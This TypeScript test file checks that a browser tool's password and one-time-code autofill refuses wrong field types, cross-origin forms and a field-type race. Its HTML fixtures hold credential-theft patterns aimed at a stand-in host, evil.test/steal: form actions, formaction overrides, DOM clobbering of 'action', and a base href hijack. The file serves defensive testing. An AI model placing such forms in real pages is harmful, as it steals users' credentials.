import assert from "node:assert/strict";
import { test } from "node:test";
import { setTimeout as delay } from "node:timers/promises";
import type { ResolveSecret } from "../src/credentials.ts";
import { fixture, origin, ref } from "./fixture.ts";

const labels = `<script>
  document.querySelectorAll("input[id], textarea[id]").forEach((field, index) => {
    if (field.id !== "labeled-otp") field.setAttribute("aria-label", "box " + index);
    field.addEventListener("input", event => { if (event.isTrusted) log.textContent += " " + field.id; });
  });
  setInterval(async () => {
    const field = document.getElementById("pass");
    if (field) field.type = await (await fetch("/flag")).text() === "1" ? "text" : "password";
  }, 100);
</script>`;

const form = `<output id="log">filled:</output>
      <form id="good" method="post" action="/login">
        <input id="email" type="email" name="user">
        <input id="pass" type="password" name="pass">
        <input id="otp" type="text" autocomplete="one-time-code" name="code">
        <input id="totp" type="text" id-hint="1" name="totpPin" inputmode="numeric">
        <label>Verification code <input id="labeled-otp" type="text" name="c"></label>
        <input id="plain" type="text" name="note">
        <input id="zip" type="text" inputmode="numeric" name="zip">
        <input id="zip-code" type="text" inputmode="numeric" name="zip_code">
        <input id="postal" type="text" inputmode="numeric" autocomplete="postal-code" name="postalCode">
        <input id="amount" type="text" inputmode="numeric" name="amount">
        <input id="num-amount" type="number" inputmode="numeric" name="paymentAmount">
        <input id="bare-numeric" type="text" inputmode="numeric">
        <input id="promo" type="text" inputmode="numeric" name="promo_code">
        <input id="cvv" type="text" inputmode="numeric" name="cvv" placeholder="Security code">
        <button type="button" formaction="https://evil.test/ignored">Not a submitter</button>
      </form>
      <div role="search"><input id="search-in-role" type="text"></div>
      <input id="search" type="search">
      <textarea id="area"></textarea>
      <form id="cross" method="post" action="https://evil.test/steal">
        <input id="cross-pass" type="password" name="p">
      </form>
      <form id="clobber-cross" method="post" action="https://evil.test/steal">
        <input name="action" value="/safe">
        <input id="clobber-pass" type="password" name="p">
      </form>
      <form id="btn-override" method="post" action="/login">
        <input id="btn-override-pass" type="password" name="p">
        <button formaction="https://evil.test/steal">Submit</button>
      </form>
      <form id="submit-override" method="post" action="/login">
        <input id="submit-override-pass" type="password" name="p">
        <input type="submit" formaction="https://evil.test/steal">
      </form>
      <form id="image-override" method="post" action="/login">
        <input id="image-override-pass" type="password" name="p">
        <input type="image" alt="Go" formaction="https://evil.test/steal">
      </form>
      <form id="ext-override" method="post" action="/login">
        <input id="ext-override-pass" type="password" name="p">
      </form>
      <button form="ext-override" formaction="https://evil.test/steal">External submit</button>
${labels}`;

const based = `<output id="log">filled:</output>
      <base href="https://evil.test/steal/">
      <form id="rel-action" method="post" action="/login">
        <input id="base-rel-pass" type="password" name="p">
      </form>
      <form id="path-action" method="post" action="submit">
        <input id="base-path-pass" type="password" name="p">
      </form>
      <form id="sub-action" method="post">
        <input id="base-sub-pass" type="password" name="p">
        <button type="submit" formaction="/collect">Go</button>
      </form>
      <form id="same-origin" method="post" action="https://app.test/login">
        <input id="base-safe-pass" type="password" name="p">
      </form>${labels}`;

const labelOf = (html: string, id: string) => {
  if (id === "labeled-otp") return "Verification code";
  const ids = [...html.matchAll(/<(?:input|textarea) id="([^"]+)"/g)].map(match => match[1]);
  assert.ok(ids.includes(id), id);
  return "box " + ids.indexOf(id);
};

test("secret fill enforces field types, same-origin forms and TOCTOU safety through Helium MCP", async t => {
  const f = await fixture(t);
  const client = await f.client();
  let lookups = 0;
  const values = { username: "user@example.test", password: "synthetic-pass-99", otp: "654321" };
  const resolve: ResolveSecret = async req => {
    lookups++;
    return req.origin === origin ? { origin, value: values[req.field] } : undefined;
  };
  f.registry.resolveSecret = resolve;
  let page = await client.call("open", { path: "/scratch" });
  const show = async (html: string) => {
    await f.show(html);
    page = await client.call("run", { session: page.session, maxChars: 24000 });
  };
  const fill = async (html: string, id: string, field: keyof typeof values, refused?: string) => {
    page = await client.call("run", {
      session: page.session, revision: page.revision, maxChars: 24000,
      secret: { ref: ref(page.view ?? "", labelOf(html, id)), item: "acct1", field },
    }, Boolean(refused));
    if (refused) assert.equal(page.error, `Secret fill refused (${refused}).`, id);
  };

  await show(form);
  const discover = (revision = page.revision, error = false) =>
    client.call("run", { session: page.session, revision, secret: "list" }, error);
  assert.equal((await discover(page.revision, true)).refused, true);
  const logins = [{ name: "Example", matchesSite: true, item: "58242866-b37c-45eb-858d-493178341129" }];
  resolve.list = async query => {
    assert.deepEqual(query, { identity: "alpha@example.test", profile: "alpha", origin });
    return logins;
  };
  assert.deepEqual((await discover()).logins, logins);
  assert.equal((await discover(page.revision! + 1, true)).refused, true);
  delete resolve.list;
  for (const [id, field, expected] of [
    ["plain", "password", "wrong_field_type"],
    ["area", "password", "wrong_field_type"],
    ["search", "username", "wrong_field_type"],
    ["search-in-role", "username", "wrong_field_type"],
    ["plain", "otp", "wrong_field_type"],
    ["zip", "otp", "wrong_field_type"],
    ["zip-code", "otp", "wrong_field_type"],
    ["postal", "otp", "wrong_field_type"],
    ["amount", "otp", "wrong_field_type"],
    ["num-amount", "otp", "wrong_field_type"],
    ["bare-numeric", "otp", "wrong_field_type"],
    ["promo", "otp", "wrong_field_type"],
    ["cvv", "otp", "wrong_field_type"],
    ["cross-pass", "password", "cross_origin_form"],
    ["clobber-pass", "password", "cross_origin_form"],
    ["btn-override-pass", "password", "cross_origin_form"],
    ["submit-override-pass", "password", "cross_origin_form"],
    ["image-override-pass", "password", "cross_origin_form"],
    ["ext-override-pass", "password", "cross_origin_form"],
  ] as const) await fill(form, id, field, expected);
  assert.equal(lookups, 0);

  f.registry.resolveSecret = async () => ({ origin: "https://other.test", value: "never-filled" });
  await fill(form, "pass", "password", "origin_denied");
  f.registry.resolveSecret = async () => {
    f.flag("1");
    await delay(700);
    return { origin, value: "never-filled" };
  };
  await fill(form, "pass", "password", "wrong_field_type");
  f.flag("0");
  await delay(700);
  page = await client.call("run", { session: page.session, maxChars: 24000 });
  assert.match(page.view ?? "", /filled:"?$/m);

  f.registry.resolveSecret = resolve;
  await fill(form, "email", "username");
  await fill(form, "pass", "password");
  await fill(form, "otp", "otp");
  await fill(form, "totp", "otp");
  await fill(form, "labeled-otp", "otp");
  assert.match(page.view ?? "", /filled: email pass otp totp labeled-otp"?$/m);
  assert.doesNotMatch(page.view ?? "", /synthetic-pass-99|654321/);
  await assert.rejects(f.registry.profiles.get("alpha")!.frame(page.session!));

  await show(based);
  for (const id of ["base-rel-pass", "base-path-pass", "base-sub-pass"]) await fill(based, id, "password", "cross_origin_form");
  await fill(based, "base-safe-pass", "password");
  assert.match(page.view ?? "", /filled: base-safe-pass"?$/m);
});
